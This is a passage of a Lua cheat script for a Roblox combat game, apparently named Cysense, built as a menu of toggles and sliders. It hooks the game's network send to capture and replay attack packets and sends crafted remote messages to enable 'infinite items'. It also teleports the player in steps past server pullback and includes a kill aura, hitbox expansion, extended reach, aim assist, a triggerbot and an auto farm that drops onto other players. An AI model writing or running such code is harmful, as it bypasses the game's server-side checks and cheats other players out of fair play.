if K.respawnOn and tries >= RS.MAX_TRIES and isDead(LP.Character) then
Log("WARN", "auto respawn: gave up after " .. tries .. " attempts, no respawn button was found and the packet did not work")
end
busy = false
end)
end

local function unbind()
for _, conn in ipairs(charConns) do
pcall(function() conn:Disconnect() end)
end
charConns = {}
end

local function bind(char)
unbind()
if not char then return end
local function check()
if isDead(char) then runRespawn() end
end
table.insert(charConns, char:GetAttributeChangedSignal("Alive"):Connect(check))
table.insert(charConns, char:GetAttributeChangedSignal("Health"):Connect(check))
local hum = char:FindFirstChildOfClass("Humanoid")
if hum then
table.insert(charConns, hum.Died:Connect(runRespawn))
table.insert(charConns, hum:GetPropertyChangedSignal("Health"):Connect(check))
end
table.insert(charConns, char.AncestryChanged:Connect(function(_, parent)
if not parent then runRespawn() end
end))
check()
end

track(LP.CharacterAdded:Connect(function(char)
if K.respawnOn then bind(char) end
end))

function K.respawnUnload()
K.respawnOn = false
unbind()
end

UtilitiesTab:Toggle({
Title = "Auto Respawn",
Desc = "When you die, respawns you automatically. Event based (no polling while you are alive), so it costs nothing in game.",
Default = false,
Callback = function(val)
K.respawnOn = val and true or false
if K.respawnOn then
bind(LP.Character)
else
unbind()
end
end,
})
end

Log("INFO", "feature registered: Auto Respawn")

-- ===== Item Modifications (Utilities tab) =====
UtilitiesTab:Section({ Title = "Item Modifications" })

do
local INF = {
COMBAT_SECONDS = 10,
MENU_TIMEOUT = 4,
SPAWN_TIMEOUT = 8,
DUMMY_WAIT = 1.5,
SETTLE = 0.7,
STEP = 3,
ARRIVE = 0.5,
SCAN_EVERY = 0.5,
MAP_RADIUS = 600,
PRACTICE_BAND = 300,
}

local I = {
phase = "idle",
token = 0,
lastCombat = -1e9,
menuAt = 0,
spawnAt = 0,
spawnMode = nil,
spawnPos = nil,
kit = nil,
dummy = nil,
play = nil,
dest = nil,
nextScan = 0,
mainAt = 0,
sending = false,
tapOn = false,
said = {},
conns = {},
}
K.infBusy = false

local function say(text)
notify("Infinite Items", text)
end

local function copy(t)
local c = {}
for k, v in pairs(t) do c[k] = v end
return c
end

local function unbindDeath()
for _, conn in ipairs(I.conns) do
pcall(function() conn:Disconnect() end)
end
I.conns = {}
end

local function finish(text)
unbindDeath()
I.phase = "idle"
I.dest = nil
I.said = {}
K.infBusy = false
I.lastCombat = -1e9
if text then say(text) end
end

local function bindDeath()
unbindDeath()
local char = LP.Character
if char then
table.insert(I.conns, char:GetAttributeChangedSignal("Alive"):Connect(function()
if char:GetAttribute("Alive") == false and I.phase == "main" then
finish("You died. Press Infinite Items again.")
end
end))
end
table.insert(I.conns, LP.CharacterAdded:Connect(function()
if I.phase == "main" then finish("You died. Press Infinite Items again.") end
end))
end

local function send(message)
I.sending = true
local ok, err = pcall(Net.send, message)
I.sending = false
if not ok then Log("ERROR", "infinite items: send failed: " .. tostring(err)) end
return ok
end

local function waitUntil(token, cond, timeout)
local t0 = os.clock()
while os.clock() - t0 < timeout do
if I.token ~= token then return false end
if cond() then return true end
task.wait(0.1)
end
return I.token == token and cond()
end

local function setPos(state, dest)
state.pos = dest
state.prev = dest
state.vel = Vector3.new(0, 0, 0)
state.fallDistance = 0
state.gliding = false
state.onGround = false
end

local function stepTo(state, dest)
local delta = dest - state.pos
local dist = delta.Magnitude
if dist <= INF.ARRIVE then return true end
if dist <= INF.STEP then
setPos(state, dest)
return true
end
setPos(state, state.pos + delta.Unit * INF.STEP)
return false
end

local function scanPlayers(myPos)
local bestPos, bestDist = nil, math.huge
for _, plr in ipairs(Players:GetPlayers()) do
if plr ~= LP then
local char = plr.Character
local hrp = char and char:FindFirstChild("HumanoidRootPart")
if hrp and BLOCK and char:GetAttribute("Alive") ~= false and char:GetAttribute("Gamemode") ~= "spectator" then
local pos = hrp.Position / BLOCK
local inPracticeRow = I.spawnPos and math.abs(pos.Z - I.spawnPos.Z) <= INF.PRACTICE_BAND
if not inPracticeRow then
local dist = (pos - myPos).Magnitude
if dist < bestDist then bestDist, bestPos = dist, pos end
end
end
end
end
return bestPos, bestDist
end

local function onInfTick(state)
if I.phase ~= "main" then return end
local now = os.clock()
local char = LP.Character
local gone = not state or not isAlive() or (char and char:GetAttribute("Gamemode") == "spectator")
if gone then
if now - I.mainAt > 1.5 then finish("You died. Press Infinite Items again.") end
return
end
if now >= I.nextScan then
I.nextScan = now + INF.SCAN_EVERY
local pos, dist = scanPlayers(state.pos)
if not pos then
I.dest = nil
K.infBusy = false
if not I.said.none then
I.said.none = true
say("No players found in the main map yet, waiting here.")
end
else
I.said.none = nil
if dist > INF.MAP_RADIUS or I.dest then
if not I.dest and not I.said.go then
I.said.go = true
say("Teleporting to the main map...")
end
I.dest = pos + Vector3.new(0, 1, 0)
K.infBusy = true
end
end
end
if I.dest then
if stepTo(state, I.dest) then
I.dest = nil
I.said.go = nil
K.infBusy = false
end
end
end

local function onEvent(name, data)
if type(data) ~= "table" then return end
local now = os.clock()
if name == "menu" then
I.menuAt = now
elseif name == "spawn" then
if type(data.kit) == "string" then I.kit = data.kit end
I.spawnMode = data.mode
if typeof(data.pos) == "Vector3" then I.spawnPos = data.pos end
I.spawnAt = now
elseif name == "dummySettings" then
I.dummy = copy(data)
elseif name == "hurt" then
local char = LP.Character
local myId = char and char:GetAttribute("EntityId")
if (myId ~= nil and data.id == myId and data.attacker ~= nil) or data.attacker == LP.UserId then
I.lastCombat = now
end
end
end

local originalSend = Net.send
local function tap(message, ...)
if I.tapOn and not I.sending and type(message) == "table" and message.a == "play" then
pcall(function()
local cap = {kit = message.kit}
if type(message.layout) == "table" then cap.layout = {table.unpack(message.layout)} end
if type(message.keepOffhand) == "table" then cap.keepOffhand = {table.unpack(message.keepOffhand)} end
I.play = cap
if type(message.kit) == "string" then I.kit = message.kit end
end)
end
return originalSend(message, ...)
end
if type(originalSend) == "function" then
I.tapOn = pcall(function() Net.send = tap end)
end

task.spawn(function()
local okRemote, event = pcall(function()
local remotes = ReplicatedStorage:WaitForChild("GameShared", 10):WaitForChild("Remotes", 10)
return remotes:WaitForChild("Event", 10)
end)
if not okRemote or not event then
Log("WARN", "infinite items: Event remote not found, combat check and kit detection are off")
return
end
track(event.OnClientEvent:Connect(onEvent))
end)

local function fail(text)
I.phase = "idle"
K.infBusy = false
say(text)
end

local function start()
if I.phase == "setup" then say("Already working on it...") return end
if I.phase == "main" then
if isAlive() then say("Already active. It ends when you die.") return end
finish()
end
if K.farmOn then say("Turn Auto Farm off first.") return end
if isAlive() and os.clock() - I.lastCombat < INF.COMBAT_SECONDS then
say("You are in combat. Get out of combat first.")
return
end
local kit = I.kit
if type(kit) ~= "string" then
local attr = LP.Character and LP.Character:GetAttribute("Kit")
if type(attr) == "string" then kit = attr end
end
if type(kit) ~= "string" then
say("Kit not detected yet. Respawn once (or press Play) so it can be read, then try again.")
return
end

I.phase = "setup"
K.infBusy = true
I.token = I.token + 1
local token = I.token
say("Setting up the practice arena with your kit: " .. kit)

task.spawn(function()
local ok, err = pcall(function()
local mark = os.clock()
send({a = "menu"})
waitUntil(token, function() return I.menuAt > mark end, INF.MENU_TIMEOUT)
if I.token ~= token then return end
task.wait(0.3)

I.dummy = nil
local spawnMark = os.clock()
local play = {a = "play", kit = kit, mode = "practice"}
local cap = I.play
if cap and cap.kit == kit then
play.layout = cap.layout
play.keepOffhand = cap.keepOffhand
end
send(play)
local entered = waitUntil(token, function()
return I.spawnAt > spawnMark and I.spawnMode == "practice"
end, INF.SPAWN_TIMEOUT)
if I.token ~= token then return end
if not entered then fail("Could not enter the practice arena.") return end

waitUntil(token, function() return I.dummy ~= nil end, INF.DUMMY_WAIT)
if I.token ~= token then return end
task.wait(INF.SETTLE)
local settings = I.dummy and copy(I.dummy) or {
totems = false, knockback = true, shield = false, style = "mix",
armor = true, immortal = false, mode = "stand",
}
settings.infiniteItems = true
settings.kit = kit
send({a = "dummy", settings = settings})
task.wait(INF.SETTLE)
if I.token ~= token then return end

I.phase = "main"
I.mainAt = os.clock()
I.nextScan = 0
I.dest = nil
I.said = {}
bindDeath()
say("Infinite items ON. It lasts until you die.")
Log("INFO", "infinite items: practice set up for kit " .. kit .. ", heading to the main map")
end)
if not ok then
Log("ERROR", "infinite items failed: " .. tostring(err))
if I.phase == "setup" then fail("Infinite Items failed, check the debug log.") end
end
end)
end

table.insert(Controller.beforeTick, 1, K.guard("Infinite Items", onInfTick))

function K.infUnload()
I.token = I.token + 1
I.tapOn = false
unbindDeath()
I.phase = "idle"
K.infBusy = false
if Net.send == tap then pcall(function() Net.send = originalSend end) end
end

UtilitiesTab:Slider({
Title = "Infinite Items Teleport Speed",
Desc = "Blocks moved per tick while travelling to the main map (about 30 ticks a second). Lower is slower and gets you pulled back less. If you get teleported back, turn it down.",
Step = 0.5,
Value = {Min = 0.5, Max = 8, Default = 3},
Callback = function(val)
INF.STEP = tonumber(val) or 3
end,
})

UtilitiesTab:Button({
Title = "Infinite Items",
Desc = "Enters the practice arena with your current kit, turns on its Infinite Items setting, then teleports you to the main map (and to the next one when it changes) until you die. Press it again after dying. Will not start while you are in combat.",
Callback = function()
local ok, err = pcall(start)
if not ok then Log("ERROR", "infinite items button: " .. tostring(err)) end
end,
})
end

Log("INFO", "feature registered: Infinite Items")

for _, emptyTab in ipairs({VisualsTab}) do
pcall(function() emptyTab:Paragraph({Title = "Coming soon", Desc = "Nothing here yet."}) end)
end

local function makeFloatBtn(text, callback, xOffset, lockFn, yScale)
local gui = Instance.new("ScreenGui")
gui.ResetOnSpawn = false
gui.ZIndexBehavior = Enum.ZIndexBehavior.Sibling
gui.Parent = LP:WaitForChild("PlayerGui")
local btn = Instance.new("TextButton")
btn.Size = UDim2.new(0, 72, 0, 72)
btn.Position = UDim2.new(1, xOffset, yScale or 0.5, 0)
btn.BackgroundColor3 = Color3.fromRGB(13, 13, 17)
btn.BackgroundTransparency = 0.45
btn.TextColor3 = Color3.fromRGB(255, 255, 255)
btn.Text = text
btn.Font = Enum.Font.GothamBold
btn.TextSize = 13
btn.BorderSizePixel = 0
btn.Parent = gui
local c = Instance.new("UICorner")
c.CornerRadius = UDim.new(0, 10)
c.Parent = btn
local drag, dragStart, startPos, wasDragged = false, nil, nil, false
btn.InputBegan:Connect(function(i)
if i.UserInputType == Enum.UserInputType.Touch or i.UserInputType == Enum.UserInputType.MouseButton1 then
drag = true; wasDragged = false; dragStart = i.Position; startPos = btn.Position
end
end)
btn.InputChanged:Connect(function(i)
local locked = lockFn and lockFn() or false
if drag and not locked and (i.UserInputType == Enum.UserInputType.Touch or i.UserInputType == Enum.UserInputType.MouseMove) then
local d = i.Position - dragStart
if math.abs(d.X) > 10 or math.abs(d.Y) > 10 then wasDragged = true end
btn.Position = UDim2.new(startPos.X.Scale, startPos.X.Offset + d.X, startPos.Y.Scale, startPos.Y.Offset + d.Y)
end
end)
btn.InputEnded:Connect(function(i)
if i.UserInputType == Enum.UserInputType.Touch or i.UserInputType == Enum.UserInputType.MouseButton1 then
local wasPressed = drag
drag = false
if wasDragged then K.autosaveDirty = true end
if wasPressed and not wasDragged then task.spawn(callback) end
end
end)
K.floatReg = K.floatReg or {}
K.floatReg[text] = {gui = gui, btn = btn}
return gui, btn
end


local UserInputService = game:GetService("UserInputService")
K.carts = {}
K.keys = {}
K.captureId = nil
K.captureStamp = 0
local carts = K.carts

local function isPC()
return UserInputService.KeyboardEnabled
end


function K.refreshCarts()
for _, cart in pairs(carts) do
if cart.gui then
cart.gui.Enabled = (cart.on and cart.btnOn and (not cart.canShow or cart.canShow())) and true or false
end
end
end

function K.updateKeyLabel(id)
local cart = carts[id]
if not (cart and cart.keyEl) then return end
local key = K.keys[id]
local text = "Press here! Current: " .. (key and key.Name or "none")
pcall(function() cart.keyEl:SetDesc(text) end)
end

function K.beginKeybind(id)
local cart = carts[id]
if not cart then return end
if not isPC() then
notify(cart.name, "Keybinds are only for PC! Use the " .. cart.lower .. " button.")
return
end
if not cart.on then
notify(cart.name, "Turn on " .. cart.cap .. " first!")
return
end
K.captureId = id
K.captureStamp = os.clock()
local stamp = K.captureStamp
notify(cart.name, "Press a key for " .. cart.lower .. "!")
task.delay(10, function()
if K.captureId == id and K.captureStamp == stamp then
K.captureId = nil
notify(cart.name, "Keybind cancelled")
end
end)
end

local function buildCartControls(id, name, lower, cap, description, tab, opts)
tab = tab or CombatTab
opts = opts or {}
local cart = {id = id, name = name, lower = lower, cap = cap, on = false, btnOn = false, locked = false, lastWarn = 0}
carts[id] = cart

if not opts.noSection then tab:Section({ Title = name }) end

cart.toggleEl = tab:Toggle({
Title = name,
Desc = description,
Default = false,
Callback = function(val)
cart.on = val and true or false
K.refreshCarts()
end,
})

if opts.afterToggle then opts.afterToggle(tab) end

cart.keyEl = tab:Button({
Title = opts.keyTitle or (name .. " Keybind"),
Desc = "Press here! Current: none",
Callback = function()
K.beginKeybind(id)
end,
})

cart.buttonEl = tab:Toggle({
Title = opts.buttonTitle or (name .. " Button"),
Desc = "Mobile: shows a floating " .. (opts.buttonText or name:upper()) .. " button. Needs " .. lower .. " on.",
Default = false,
Callback = function(val)
if val and not K.loading and not cart.on then
notify(name, "Turn " .. lower .. " on first!")
cart.btnOn = false
K.forceToggle(cart.buttonEl, false)
else
cart.btnOn = val and true or false
end
K.refreshCarts()
end,
})

cart.lockEl = tab:Toggle({
Title = opts.lockTitle or ("Lock " .. name .. " Button"),
Desc = "Pins the floating button so taps never drag it. Needs the " .. lower .. " button on.",
Default = false,
Callback = function(val)
if val and not K.loading and not cart.btnOn then
notify(name, "Turn " .. lower .. " button on first!")
cart.locked = false
K.forceToggle(cart.lockEl, false)
else
cart.locked = val and true or false
end
end,
})
return cart
end


K.hitboxOn = false
K.hitboxSize = 0.5
K.reachOn = false
K.reachRange = 3.5
K.origCreatorReach = LP:GetAttribute("CreatorReach")


function K.applyReach()
LP:SetAttribute("CreatorReach", K.reachOn and K.reachRange or K.origCreatorReach)
if K.reachOn and K.reachRange > 4.5 and not K.reachWarned and not K.loading then
K.reachWarned = true
notify("Reach", "This amount of reach might not register all hits")
end
end

local webCache = {t = 0, cells = {}}

local function webCells()
local now = os.clock()
if now - webCache.t < 0.25 then return webCache.cells end
local cells = {}
local folder = World.folder and World.folder:FindFirstChild("Webs")
if folder and BLOCK then
for _, part in ipairs(folder:GetDescendants()) do
if part:IsA("BasePart") then
local p = part.Position / BLOCK
cells[math.floor(p.X) .. "," .. math.floor(p.Y) .. "," .. math.floor(p.Z)] = true
end
end
end
webCache.t, webCache.cells = now, cells
return cells
end


local function fullyWebbed(feet, hw, h)
local cells = webCells()
if next(cells) == nil then return false end
for _, dx in ipairs({-hw, 0, hw}) do
for _, dy in ipairs({0.05, h / 2, h - 0.05}) do
for _, dz in ipairs({-hw, 0, hw}) do
local p = feet + Vector3.new(dx, dy, dz)
if not cells[math.floor(p.X) .. "," .. math.floor(p.Y) .. "," .. math.floor(p.Z)] then return false end
end
end
end
return true
end





function K.hitboxApply(enabled)
if enabled and not K.pickRestore then
local original = World.pick
if type(original) ~= "function" then
warn("[Cysense] hitbox: World.pick not found")
return
end
World.pick = function(eye, look, reach, expand, ...)
local target, dist = original(eye, look, reach, expand, ...)
if target or not K.hitboxOn then return target, dist end
local size = math.max(tonumber(expand) or 0, tonumber(K.hitboxSize) or 0)
local ok, target2, dist2 = pcall(original, eye, look, reach, size, ...)
if ok and type(target2) == "table" and target2.feet and type(target2.width) == "number" and type(target2.height) == "number" then
if K.isOwnerModel(target2.model) then return target, dist end
if not fullyWebbed(target2.feet, target2.width / 2 * 0.98, target2.height) then
return target2, dist2
end
end
return target, dist
end
K.pickRestore = function()
World.pick = original
K.pickRestore = nil
end
elseif not enabled and K.pickRestore then
pcall(K.pickRestore)
end
end

K.farmOn = false
K.farmMethod = "Smart Mode"
K.killAuraOn = false
K.killAuraRange = 3.5
K.killAuraCps = 12
K.killAuraDirect = true
K.KA_MAX_PER_TICK = 6
K.KA_MAX_TARGETS = 8
K.KA_MAX_SENDS = 60
K.ka = {acc = 0, dacc = 0, last = os.clock(), listAt = 0, list = nil, template = nil, templateSlot = nil, sending = false, tapOn = false, warned = false}
function K.killAuraReset()
local ka = K.ka
ka.acc = 0
ka.dacc = 0
ka.last = os.clock()
ka.list = nil
end

CombatTab:Section({ Title = "Farming Modules" })

CombatTab:Toggle({
Title = "Auto Farm",
Desc = "Teleports above the nearest player, drops onto them and smashes them with your mace, again and again. Skips players under a roof or inside a web, and waits in the air when nobody can be targeted. Needs a mace in your hotbar.",
Default = false,
Callback = function(val)
K.farmOn = val and true or false
end,
})

CombatTab:Dropdown({
Title = "Mace Method",
Desc = "Breach Mace or Density Mace: that mace first (the other one if it is missing). Smart Mode: uses whichever mace in your hotbar fits the fall.",
Values = {"Breach Mace", "Density Mace", "Smart Mode"},
Value = "Smart Mode",
Callback = function(option)
if type(option) == "table" then option = option[1] end
if option then K.farmMethod = option end
end,
})

CombatTab:Section({ Title = "Kill Aura" })

CombatTab:Toggle({
Title = "Kill Aura",
Desc = "Attacks every player inside the range at once, by itself, with whatever you are holding. It never turns you or pulls you toward them, so you walk wherever you want. Skips players behind walls and stands down while you eat, draw a bow or run another module.",
Default = false,
Callback = function(val)
K.killAuraOn = val and true or false
K.killAuraReset()
end,
})

CombatTab:Slider({
Title = "Kill Aura Range",
Desc = "Distance in blocks. The server normally accepts hits up to about 3.75 blocks, so go higher only with Reach on.",
Step = 0.1,
Value = {Min = 1, Max = 6, Default = 3.5},
Callback = function(val)
K.killAuraRange = tonumber(val) or 3.5
end,
})

CombatTab:Slider({
Title = "Kill Aura CPS",
Desc = "Clicks per second, and every click hits everyone in range. Fast mode sends them straight to the server every frame, so high values work, but the server's weapon cooldown and remote limits decide how many count. Very high values can lag or kick you.",
Step = 1,
Value = {Min = 1, Max = 1000, Default = 12},
Callback = function(val)
K.killAuraCps = math.clamp(math.floor(tonumber(val) or 12), 1, 1000)
end,
})

CombatTab:Toggle({
Title = "Kill Aura Fast Mode",
Desc = "Copies a real attack of yours and sends it straight to every player in range. The first hit after you switch weapons goes through the game's own attack queue. Turn it off if hits stop registering: the aura then uses the game's queue only, which is limited to the game's 20 ticks a second.",
Default = true,
Callback = function(val)
K.killAuraDirect = val and true or false
K.killAuraReset()
end,
})

-- ===== Aim Modules (Combat tab > Aim Assist) =====
CombatTab:Section({ Title = "Aim Modules" })

do
local AA = {
mode = "FOV",
smooth = 50,
fov = 20,
sticky = true,
maxBlocks = 100,
part = "Upper Torso",
engaged = false,
lockKey = nil,
lastHint = 0,
}
K.aa = AA

local function wrapPi(a)
return (a + math.pi) % (2 * math.pi) - math.pi
end

local function myAlive()
local char = LP.Character
if not char or Controller.state == nil then return false end
return char:GetAttribute("Alive") ~= false
end

-- aim point: the chosen body part, with a body-height estimate as fallback
local PARTS = {
["Head"] = {names = {"Head"}, frac = 0.93},
["Upper Torso"] = {names = {"UpperTorso", "Torso"}, frac = 0.72},
["Lower Torso"] = {names = {"LowerTorso", "HumanoidRootPart"}, frac = 0.5},
["Legs"] = {names = {"LeftUpperLeg", "Left Leg"}, frac = 0.22},
}
AA.partList = {"Head", "Upper Torso", "Lower Torso", "Legs"}

local function torsoPoint(t)
local height = tonumber(t.height) or (Config and tonumber(Config.HEIGHT)) or 1.8
local def = PARTS[AA.part] or PARTS["Upper Torso"]
if t.model then
for _, partName in ipairs(def.names) do
local okPart, part = pcall(t.model.FindFirstChild, t.model, partName)
if okPart and part and part:IsA("BasePart") and BLOCK then
local p = part.Position / BLOCK
local off = p - t.feet
if math.abs(off.X) < 2.5 and math.abs(off.Z) < 2.5 and off.Y > 0 and off.Y < height + 1 then
return p
end
end
end
end
return t.feet + Vector3.new(0, height * def.frac, 0)
end

local function visible(eye, dir, dist)
local ok, wall = pcall(World.blockRay, eye, dir, dist, {"Solid"})
if not ok then return true end
return not (wall and wall.dist and wall.dist < dist - 0.5)
end

local function gather(eye, look, fovCos)
local list = {}
for _, t in ipairs(World.targets()) do
if t.feet and t.model ~= LP.Character and not (t.model and K.isOwnerModel(t.model)) then
local alive = true
if t.model then
local okAttr, attr = pcall(t.model.GetAttribute, t.model, "Alive")
if okAttr and attr == false then alive = false end
end
if alive then
local point = torsoPoint(t)
local delta = point - eye
local dist = delta.Magnitude
if dist > 0.5 and dist <= AA.maxBlocks then
local dir = delta / dist
local dot = look:Dot(dir)
if dot >= fovCos then
table.insert(list, {
t = t, dir = dir, dist = dist, dot = dot,
key = (t.id ~= nil) and t.id or t.model,
})
end
end
end
end
end
return list
end

local function pickTarget(eye, look, fovCos, stickyKey)
local list = gather(eye, look, fovCos)
if #list == 0 then return nil end
if stickyKey ~= nil then
for _, c in ipairs(list) do
if c.key == stickyKey and visible(eye, c.dir, c.dist) then return c end
end
end
table.sort(list, function(a, b) return a.dot > b.dot end)
for _, c in ipairs(list) do
if visible(eye, c.dir, c.dist) then return c end
end
return nil
end

function AA.syncButton()
local cart = carts.aim
if cart and cart.btn then
cart.btn.Text = AA.engaged and "AIM: ON" or "AIM ASSIST"
end
end

function AA.press()
local cart = carts.aim
if not cart or not cart.on then return end
if AA.mode ~= "Toggle" then
if os.clock() - AA.lastHint > 1.5 then
AA.lastHint = os.clock()
notify("Aim Assist", "FOV mode is always active. Set the mode to Toggle to use the key or button.")
end
return
end
AA.engaged = not AA.engaged
AA.lockKey = nil
AA.syncButton()
if UserInputService.KeyboardEnabled then
notify("Aim Assist", AA.engaged and "Aim assist engaged" or "Aim assist released")
end
end

local function onAimFrame(dt)
local cart = carts.aim
if not cart then return end
if not cart.on then
if AA.engaged then
AA.engaged = false
AA.lockKey = nil
AA.syncButton()
end
return
end
local toggleMode = AA.mode == "Toggle"
if not (AA.mode == "FOV" or AA.engaged) then
AA.lockKey = nil
return
end
if not myAlive() or K.sideJob() or K.elyTarget or UserInputService:GetFocusedTextBox() then return end
local eye = Controller.eye()
if not eye then return end
local look = Controller.look()
local fovCos = toggleMode and -1 or math.cos(math.rad(AA.fov))
local pick = pickTarget(eye, look, fovCos, (toggleMode and AA.sticky) and AA.lockKey or nil)
if not pick then
if toggleMode then AA.lockKey = nil end
return
end
if toggleMode then AA.lockKey = pick.key end
local dir = pick.dir
local wantYaw = math.atan2(-dir.X, -dir.Z)
local wantPitch = math.asin(math.clamp(dir.Y, -0.999, 0.999))
local dYaw = wrapPi(wantYaw - Controller.yaw)
local dPitch = wantPitch - Controller.pitch
if math.sqrt(dYaw * dYaw + dPitch * dPitch) <= 0.0015 then return end
local speed = 1.5 + 40 * (1 - AA.smooth / 100) ^ 2
local alpha = 1 - math.exp(-speed * math.min(dt or 0.016, 0.1))
local maxPitch = math.rad(89)
Controller.yaw = Controller.yaw + dYaw * alpha
Controller.pitch = math.clamp(Controller.pitch + dPitch * alpha, -maxPitch, maxPitch)
end

track(RunService.RenderStepped:Connect(K.guard("Aim Assist", onAimFrame)))

buildCartControls("aim", "Aim Assist", "aim assist", "Aim assist",
"FOV mode: smoothly pulls your aim onto the upper torso of whoever is closest to your crosshair (inside the FOV below, not behind walls). Toggle mode: the keybind or button locks your aim onto the player closest to your crosshair until you press it again.",
CombatTab, {
noSection = true,
buttonText = "AIM ASSIST",
buttonTitle = "Aim Assist Button",
keyTitle = "Aim Assist Keybind",
lockTitle = "Lock Aim Assist Button",
afterToggle = function(tab)
tab:Dropdown({
Title = "Aim Assist Target Part",
Desc = "Body part the aim assist pulls onto. Falls back to an estimate by height if the part is missing.",
Values = AA.partList,
Value = "Upper Torso",
Callback = function(option)
if type(option) == "table" then option = option[1] end
if option then AA.part = option end
end,
})
tab:Dropdown({
Title = "Aim Assist Mode",
Desc = "FOV: always active on anyone near your crosshair. Toggle: only active after you press the keybind or button.",
Values = {"FOV", "Toggle"},
Value = "FOV",
Callback = function(option)
if type(option) == "table" then option = option[1] end
if option then
AA.mode = option
AA.engaged = false
AA.lockKey = nil
AA.syncButton()
K.refreshCarts()
end
end,
})
tab:Slider({
Title = "Aim Assist Smoothness",
Desc = "Higher is smoother and slower, lower snaps faster onto the target.",
Step = 1,
Value = {Min = 1, Max = 100, Default = 50},
Callback = function(val)
AA.smooth = tonumber(val) or 50
end,
})
tab:Slider({
Title = "Aim Assist FOV",
Desc = "FOV mode only: radius in degrees around your crosshair where players get picked up.",
Step = 1,
Value = {Min = 5, Max = 90, Default = 20},
Callback = function(val)
AA.fov = tonumber(val) or 20
end,
})
tab:Toggle({
Title = "Aim Assist Sticky Lock",
Desc = "Toggle mode only: stays on the same target until you release it. Off: re-picks whoever is closest to your crosshair every frame.",
Default = true,
Callback = function(val)
AA.sticky = val and true or false
AA.lockKey = nil
end,
})
tab:Slider({
Title = "Aim Assist Max Distance",
Desc = "Players further away than this many blocks are ignored.",
Step = 1,
Value = {Min = 5, Max = 300, Default = 100},
Callback = function(val)
AA.maxBlocks = tonumber(val) or 100
end,
})
end,
})
carts.aim.start = AA.press
carts.aim.canShow = function()
return UserInputService.TouchEnabled and AA.mode == "Toggle"
end
Log("INFO", "feature registered: Aim Assist")
end

-- ===== Triggerbot (Combat tab) =====
CombatTab:Section({ Title = "Triggerbot" })

do
local TB = {
on = false,
response = 1,
readySince = nil,
lastAttack = 0,
tracksCd = nil,
}
K.tb = TB
local MIN_GAP = 0.1
local FALLBACK_CHARGE = 0.65
local DEFAULT_REACH = 3

local function heldId()
local sel = Hands.inv and Hands.inv.selected
local item = sel and hotbarAt(sel)
if type(item) == "table" then return item.id end
return nil
end

-- crosshair check with the game's own hitbox: the Cysense hitbox wrapper is switched off for this one call
local function pointedTarget()
local eye = Controller.eye()
if not eye then return nil end
local reach = tonumber(LP:GetAttribute("CreatorReach")) or DEFAULT_REACH
local savedHitbox = K.hitboxOn
K.hitboxOn = false
local ok, target = pcall(World.pick, eye, Controller.look(), reach, 0)
K.hitboxOn = savedHitbox
if not ok or type(target) ~= "table" then return nil end
if target.model and (target.model == LP.Character or K.isOwnerModel(target.model)) then return nil end
return target
end

-- fully charged check: the game's own item cooldown when it tracks one, a fixed charge time otherwise
local function weaponReady(now)
local id = heldId()
local frac = nil
if id and type(Hands.cooldownFraction) == "function" then
local ok, v = pcall(Hands.cooldownFraction, id)
if ok and type(v) == "number" then frac = v end
end
if frac and frac > 0 then
if not TB.tracksCd and now - TB.lastAttack < 0.5 then
TB.tracksCd = true
Log("INFO", "triggerbot: the game tracks the weapon cooldown")
end
return false
end
if TB.tracksCd then return now - TB.lastAttack >= MIN_GAP end
return now - TB.lastAttack >= FALLBACK_CHARGE
end

local function onTriggerFrame()
if not TB.on then
TB.readySince = nil
return
end
if not isAlive() or K.sideJob() or K.elyTarget or Hands.using or UserInputService:GetFocusedTextBox() then
TB.readySince = nil
return
end
local now = os.clock()
if not pointedTarget() or not weaponReady(now) then
TB.readySince = nil
return
end
if not TB.readySince then TB.readySince = now end
local delay = (TB.response - 1) / 99 * 0.5
if now - TB.readySince < delay then return end
TB.readySince = nil
TB.lastAttack = now
pcall(Input.setVirtual, "attack", true)
task.delay(0.06, function()
pcall(Input.setVirtual, "attack", false)
end)
end

track(RunService.Heartbeat:Connect(K.guard("Triggerbot", onTriggerFrame)))

CombatTab:Toggle({
Title = "Triggerbot",
Desc = "Attacks with whatever you are holding once your crosshair is on a player (the game's normal hitbox, not the Cysense hitbox). Keeps attacking after every fully charged hit while you stay on them.",
Default = false,
Callback = function(val)
TB.on = val and true or false
TB.readySince = nil
end,
})
CombatTab:Slider({
Title = "Triggerbot Response",
Desc = "1 = fastest response possible, 100 = slowest (waits up to half a second before each hit).",
Step = 1,
Value = {Min = 1, Max = 100, Default = 1},
Callback = function(val)
TB.response = math.clamp(tonumber(val) or 1, 1, 100)
end,
})
Log("INFO", "feature registered: Triggerbot")
end

CombatTab:Section({ Title = "Sword PVP" })

CombatTab:Toggle({
Title = "Hitbox",
Desc = "Enlarges other players' hitboxes for your attacks, so a swing that passes next to them still counts. Does not work with the spear (the server resolves spear jabs). Players fully inside a web are skipped.",
Default = false,
Callback = function(val)
K.hitboxOn = val and true or false
K.hitboxApply(K.hitboxOn)
end,
})

CombatTab:Slider({
Title = "Hitbox Size",
Desc = "Blocks added around the hitbox on every side.",
Step = 0.05,
Value = {Min = 0.1, Max = 5, Default = 0.5},
Callback = function(val)
K.hitboxSize = val
end,
})

CombatTab:Toggle({
Title = "Reach",
Desc = "Lets your weapon attack from further than the normal 3 blocks.",
Default = false,
Callback = function(val)
K.reachOn = val and true or false
K.applyReach()
end,
})

CombatTab:Slider({
Title = "Reach Range",
Desc = "Attack range in blocks. The server allows about 3.75 (reach 3 x 1.25), longer hits are probably rejected.",
Step = 0.1,
Value = {Min = 3, Max = 6, Default = 3.5},
Callback = function(val)
K.reachRange = val
K.applyReach()
end,
})

buildCartControls("insta", "Insta Cart", "insta cart", "Insta cart",
"Rail, TNT cart, then a bow drawn and released at the cart. Needs rail, TNT minecart, bow and arrows.")
buildCartControls("xbow", "Xbow Cart", "xbow cart", "Xbow cart",
"Rail, TNT cart, flint n steel, then a crossbow shot. Needs rail, TNT minecart, flint n steel, crossbow and arrows.")

CombatTab:Section({ Title = "Cart Refill" })

CombatTab:Toggle({
Title = "Auto Refill Carts",
Desc = "After a cart is used, silently puts another TNT minecart from your inventory into its hotbar slot. No inventory screen opens.",
Default = true,
Callback = function(val)
K.refillOn = val and true or false
end,
})

K.maceOn = false
K.maceSwitch = true
K.macePriority = "Smart"
K.maceSilent = true
K.maceElytraDive = true
K.elyType = "Chain"
K.elyMode = "Camera"
K.elyBoost = "Use Fireworks"
K.spearMode = "Use Rockets"
K.spearMethod = "Camlock"
K.tmMethod = "Camera"
K.tmMode = "Chain"
K.lungeSpeed = 0.1
K.autoPotionOn = false
K.potionBtnLocked = false
K.potionPick = {fire_resistance = false, swiftness = false, strength = false}
K.POTION_LABELS = {
